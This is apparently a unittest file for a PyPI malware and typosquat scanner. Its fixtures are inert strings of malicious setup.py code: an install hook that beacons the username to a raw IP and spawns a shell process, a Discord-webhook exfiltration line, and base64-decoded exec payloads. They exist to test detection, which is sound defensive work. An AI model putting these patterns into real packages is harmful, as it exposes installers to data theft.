"""Offline tests for the full-registry scan (pypi_sweep.py, name_screen.py, code_scan.py).

Malicious-looking fixtures below are inert strings packed into in-memory
archives; the scanner only parses them, nothing is ever executed.
"""
import io
import json
import tarfile
import tempfile
import unittest
import zipfile
from datetime import datetime, timezone
from pathlib import Path

import code_scan
import name_screen
import pypi_sweep

NOW = datetime(2026, 11, 21, tzinfo=timezone.utc)


def payload(version="0.0.1", summary="", files=True, uploaded="2026-11-20T10:00:00Z"):
    f = {"filename": "x-0.0.1.tar.gz", "url": "https://files.example/x.tar.gz", "size": 1200,
         "packagetype": "sdist", "digests": {"sha256": "ab" * 32}, "upload_time_iso_8601": uploaded}
    return {"info": {"version": version, "summary": summary, "description": "", "project_urls": None},
            "releases": {version: [f] if files else []}, "urls": [f] if files else []}


class SweepRecordTests(unittest.TestCase):
    def test_placeholder_project_is_suspicious_and_keeps_file_list(self):
        rec = pypi_sweep.make_record("x", "ok", payload(), "", "t", NOW)
        self.assertEqual(rec["status"], "FOUND_SUSPICIOUS")
        self.assertEqual(rec["files"][0]["packagetype"], "sdist")
        self.assertEqual(rec["latest_upload_utc"], "2026-11-20T10:00:00Z")

    def test_not_found_and_error_records(self):
        self.assertEqual(pypi_sweep.make_record("y", "not_found", None, "HTTP 404", "t", NOW)["kind"], "not_found")
        self.assertEqual(pypi_sweep.make_record("y", "error", None, "timeout", "t", NOW)["kind"], "error")


class SweepRunTests(unittest.TestCase):
    def test_resume_skips_done_and_retries_errors(self):
        calls = []

        def fake_fetch(name, now, timeout, retries):
            calls.append(name)
            kind = "error" if name == "bad" and len(calls) < 4 else "ok"
            return pypi_sweep.make_record(name, kind, payload() if kind == "ok" else None, "boom", "t", now)

        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "records.jsonl"
            pypi_sweep.run_sweep(["a", "bad", "c"], out, workers=2, now=NOW, fetch=fake_fetch)
            self.assertEqual(sorted(calls), ["a", "bad", "c"])
            calls.clear()
            pypi_sweep.run_sweep(["a", "bad", "c", "d"], out, workers=2, now=NOW, fetch=fake_fetch)
            self.assertEqual(calls, ["d"])  # resume: only the new name
            calls.extend(["pad", "pad"])  # make the next "bad" fetch succeed
            pypi_sweep.run_sweep(["a", "bad", "c", "d"], out, workers=2, now=NOW, fetch=fake_fetch,
                                 retry_errors=True)
            latest = pypi_sweep.latest_records(out)
            self.assertEqual(latest["bad"]["kind"], "ok")
            self.assertEqual(pypi_sweep.summarize(out)["records"], 4)

    def test_truncated_last_line_is_tolerated(self):
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "records.jsonl"
            out.write_text(json.dumps({"name": "a", "kind": "ok"}) + "\n{\"name\": \"b\", \"ki", encoding="utf-8")
            self.assertEqual([r["name"] for r in pypi_sweep.iter_records(out)], ["a"])


def make_archive(files: dict, fmt: str = "tar") -> bytes:
    buf = io.BytesIO()
    if fmt == "zip":
        with zipfile.ZipFile(buf, "w") as zf:
            for path, content in files.items():
                zf.writestr(path, content)
    else:
        with tarfile.open(fileobj=buf, mode="w:gz") as tf:
            for path, content in files.items():
                data = content.encode("utf-8") if isinstance(content, str) else content
                info = tarfile.TarInfo(path)
                info.size = len(data)
                tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


BENIGN_SETUP = "from setuptools import setup\nsetup(name='demo', version='1.0', packages=['demo'])\n"
EXEC_B64_SETUP = ("import base64\nfrom setuptools import setup\n"
                  "exec(base64.b64decode('cHJpbnQoMSk='))\nsetup(name='demo')\n")
HOOK_SETUP = ("from setuptools import setup\nfrom setuptools.command.install import install\n"
              "import subprocess, getpass, urllib.request\n"
              "class Post(install):\n    def run(self):\n"
              "        urllib.request.urlopen('http://45.61.13.9/x?u=' + getpass.getuser())\n"
              "        subprocess.Popen('echo hi', shell=True)\n"
              "setup(name='demo', cmdclass={'install': Post})\n")
WEBHOOK_INIT = ("import requests, os\n"
                "requests.post('https://discord.com/api/webhooks/123/abc', data=os.environ.get('HOME'))\n")


class CodeScanTests(unittest.TestCase):
    def scan(self, files, fmt="tar", name="demo-1.0.tar.gz"):
        return code_scan.scan_archive_bytes("demo", make_archive(files, fmt), name)

    def test_benign_package_is_clean(self):
        res = self.scan({"demo-1.0/setup.py": BENIGN_SETUP, "demo-1.0/demo/__init__.py": "VERSION = '1.0'\n",
                         "demo-1.0/demo/net.py": "import requests\ndef get(u):\n    return requests.get(u)\n"})
        self.assertEqual(res.verdict, code_scan.CLEAN, res.findings)
        self.assertEqual(res.files_scanned, 3)

    def test_exec_of_decoded_payload_in_setup(self):
        res = self.scan({"demo-1.0/setup.py": EXEC_B64_SETUP})
        self.assertIn("exec_obfuscated", res.rules)
        self.assertGreaterEqual(res.score, 6)

    def test_import_alias_and_dunder_import_are_resolved(self):
        for src in ("import base64 as b\nexec(b.b64decode('eA=='))\n",
                    "exec(__import__('zlib').decompress(b'x'))\n",
                    "from base64 import b64decode as d\neval(d('eA=='))\n"):
            rules = {f.rule for f in code_scan.analyze_python("pkg/setup.py", src)}
            self.assertIn("exec_obfuscated", rules, src)

    def test_install_hook_with_network_and_process(self):
        res = self.scan({"demo-1.0/setup.py": HOOK_SETUP}, fmt="zip", name="demo-1.0.zip")
        self.assertEqual(res.verdict, code_scan.LIKELY_MALICIOUS)
        for rule in ("install_hook_exec", "setup_network", "exfil_endpoint", "recon_beacon"):
            self.assertIn(rule, res.rules)

    def test_webhook_exfil_in_init_is_defanged(self):
        res = self.scan({"demo-1.0/setup.py": BENIGN_SETUP, "demo-1.0/demo/__init__.py": WEBHOOK_INIT})
        self.assertIn("exfil_endpoint", res.rules)
        self.assertNotIn("discord.com", json.dumps(res.findings))
        self.assertNotIn("https://", json.dumps(res.findings))

    def test_private_ip_is_not_exfil(self):
        src = "URL = 'http://127.0.0.1:8000/'\nLAN = 'http://192.168.0.10/'\n"
        self.assertEqual(code_scan.analyze_python("pkg/mod.py", src), [])

    def test_pth_file_with_code(self):
        res = self.scan({"demo-1.0/demo.pth": "import os; exec(__import__('base64').b64decode('eA=='))\n"})
        self.assertIn("pth_code_exec", res.rules)
        self.assertEqual(code_scan.analyze_pth("x.pth", "import _virtualenv\n/some/path\n"), [])

    def test_unparsable_file_and_bad_archive_do_not_crash(self):
        res = self.scan({"demo-1.0/setup.py": "print 'py2'\nexec(base64.b64decode(x))\n"})
        self.assertIn("exec_obfuscated", res.rules)
        bad = code_scan.scan_archive_bytes("x", b"not an archive", "x.tar.gz")
        self.assertIn("unreadable_archive", " ".join(bad.notes))

    def test_nested_archive_is_read_in_memory(self):
        inner = make_archive({"demo-1.0/setup.py": EXEC_B64_SETUP})
        res = code_scan.scan_archive_bytes("demo", make_archive({"wrap/demo-1.0.tar.gz": inner}, "zip"), "demo.zip")
        self.assertIn("exec_obfuscated", res.rules)

    def test_choose_file_prefers_sdist_within_limit(self):
        files = [{"filename": "a-1-py3-none-any.whl", "url": "u1", "size": 10, "packagetype": "bdist_wheel"},
                 {"filename": "a-1.tar.gz", "url": "u2", "size": 10, "packagetype": "sdist"},
                 {"filename": "a-1.tar.gz", "url": "u3", "size": 10 ** 9, "packagetype": "sdist"}]
        self.assertEqual(code_scan.choose_file(files)["url"], "u2")
        self.assertIsNone(code_scan.choose_file([{"filename": "a.exe", "url": "u", "size": 1}]))


class NameScreenTests(unittest.TestCase):
    def test_one_edit(self):
        self.assertTrue(name_screen.one_edit("reqeusts", "requests"))   # swap
        self.assertTrue(name_screen.one_edit("requets", "requests"))    # delete
        self.assertTrue(name_screen.one_edit("requestss", "requests"))  # insert
        self.assertTrue(name_screen.one_edit("requasts", "requests"))   # substitute
        self.assertFalse(name_screen.one_edit("requests", "requests"))
        self.assertFalse(name_screen.one_edit("rqeuests2", "requests"))

    def test_squat_index(self):
        idx = name_screen.SquatIndex(["requests", "python-dateutil", "six"])
        self.assertEqual(idx.squat_of("reqeusts"), ["requests"])
        self.assertEqual(idx.squat_of("pythondateutil"), ["python-dateutil"])
        self.assertEqual(idx.squat_of("Requests"), [])  # the project itself
        self.assertEqual(idx.squat_of("sx"), [])        # short targets are not used

    def test_screen_reasons(self):
        recs = {
            "reqeusts": {"name": "reqeusts", "kind": "ok", "files": [{}],
                         "first_release_utc": "2020-01-01T00:00:00+00:00"},
            "brandnew": {"name": "brandnew", "kind": "ok", "files": [{}],
                         "first_release_utc": "2026-11-15T00:00:00+00:00"},
            "oldjunk": {"name": "oldjunk", "kind": "ok", "files": [{}], "status": "FOUND_SUSPICIOUS",
                        "first_release_utc": "2019-01-01T00:00:00+00:00"},
            "nofiles": {"name": "nofiles", "kind": "ok", "files": [],
                        "first_release_utc": "2026-11-15T00:00:00+00:00"},
        }
        out = {c["name"]: c["reasons"] for c in name_screen.screen(recs, ["requests"], 10, {"oldjunk"}, set(), NOW)}
        self.assertEqual(out, {"reqeusts": ["typosquat"], "brandnew": ["new_project"],
                               "oldjunk": ["known_malware_name"]})


if __name__ == "__main__":
    unittest.main()
